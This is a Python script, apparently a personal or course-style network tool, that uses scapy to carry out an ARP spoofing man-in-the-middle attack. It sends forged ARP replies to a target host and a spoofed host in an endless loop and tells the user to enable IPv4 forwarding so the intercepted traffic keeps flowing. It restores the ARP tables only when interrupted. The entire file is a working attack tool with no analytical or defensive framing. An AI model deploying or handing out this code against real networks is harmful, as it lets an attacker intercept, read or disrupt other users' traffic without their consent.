#!/usr/bin/env python
from email.policy import default

import scapy.all as scapy
import argparse

import time


def get_arguments():
    parse = argparse.ArgumentParser()
    parse.add_argument('-i' , '--interface' , dest="interface" , default="wlan0" , help="Interface")
    parse.add_argument('-t' , '--target' , dest="target" , help="Target IPv4 address")
    parse.add_argument('-s' , '--spoof' , dest="spoof" , help="Spoof IPv4 address")

    options = parse.parse_args()
    if not options.interface:
        parse.error("[-] No interface specified, use --help for more information")
    elif not options.target:
        parse.error("[-] No IP specified, use --help for more information")
    elif not options.spoof:
        parse.error("[-] No spoof ip specified, use --help for more information")
    else:
        return options

def get_mac(ip,interface):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast/arp_request
    answered_list = scapy.srp(arp_request_broadcast , iface=interface , timeout=3 , verbose=False)[0]

    return answered_list[0][1].hwsrc if answered_list else None

def spoof(target_ip,spoof_ip,interface):
    target_mac = get_mac(target_ip,interface)
    packet = scapy.ARP(op="is-at" , hwdst=target_mac , pdst=target_ip , psrc=spoof_ip)
    scapy.send(packet , iface=interface , verbose=False)

def restore(dest_ip,src_ip,interface):
    dest_mac = get_mac(dest_ip,interface)
    src_mac = get_mac(src_ip,interface)
    packet = scapy.ARP(op="is-at" , pdst=dest_ip , hwdst=dest_mac , psrc=src_ip , hwsrc=src_mac)
    scapy.send(packet , iface=interface , verbose=False ,count=4)

options = get_arguments()
target_ip = options.target
spoof_ip = options.spoof
interface = options.interface


print("\nTo enable IPv4 forwarding, run this command in a root shell: "
      "echo 1 > /proc/sys/net/ipv4/ip_forward")
print("To save warnings and errors to a file, append the following command"
      "to your terminal command: 2>scapy-warnings.log\n")
sent_packet_counter = 0
try:
    while True:
        spoof(target_ip,spoof_ip,interface)
        spoof(spoof_ip,target_ip,interface)
        sent_packet_counter = sent_packet_counter + 2
        print("\r[+] Packets sent : " + str(sent_packet_counter), end="" , flush=True)
        time.sleep(2)
except KeyboardInterrupt:
    print("\n[-] Detected CTRL+C ........ Quitting ")
    print("Restoring ARP Table \nPlease Wait ...")
    restore(target_ip,spoof_ip,interface)
    restore(spoof_ip,target_ip,interface)